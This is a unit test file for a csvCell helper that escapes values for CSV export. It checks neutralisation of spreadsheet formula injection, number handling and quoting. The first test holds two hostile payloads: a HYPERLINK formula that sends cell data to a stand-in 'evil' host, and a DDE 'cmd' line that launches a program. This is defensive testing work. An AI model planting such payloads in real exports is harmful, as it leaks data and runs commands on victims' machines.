import { csvCell } from './csv';

describe('csvCell', () => {
  it('neutralises text a spreadsheet would run as a formula', () => {
    expect(csvCell('=HYPERLINK("http://evil/?"&A1,"x")')).toBe(`"'=HYPERLINK(""http://evil/?""&A1,""x"")"`);
    expect(csvCell("+cmd|' /C calc'!A0")).toBe("'+cmd|' /C calc'!A0");
    expect(csvCell('@SUM(1)')).toBe("'@SUM(1)");
    expect(csvCell('-2+3')).toBe("'-2+3");
    expect(csvCell('\tTabbed')).toBe("'\tTabbed");
  });

  it('leaves numbers, including negative amounts, as numbers', () => {
    expect(csvCell(-500.5)).toBe('-500.5');
    expect(csvCell('-500.50')).toBe('-500.50');
    expect(csvCell(1200)).toBe('1200');
  });

  it('quotes commas, quotes and line breaks, and empties null', () => {
    expect(csvCell('Sharma, Delhi')).toBe('"Sharma, Delhi"');
    expect(csvCell('5" pipe')).toBe('"5"" pipe"');
    expect(csvCell('line\nbreak')).toBe('"line\nbreak"');
    expect(csvCell(null)).toBe('');
    expect(csvCell(undefined)).toBe('');
    expect(csvCell('ABC Traders')).toBe('ABC Traders');
  });
});
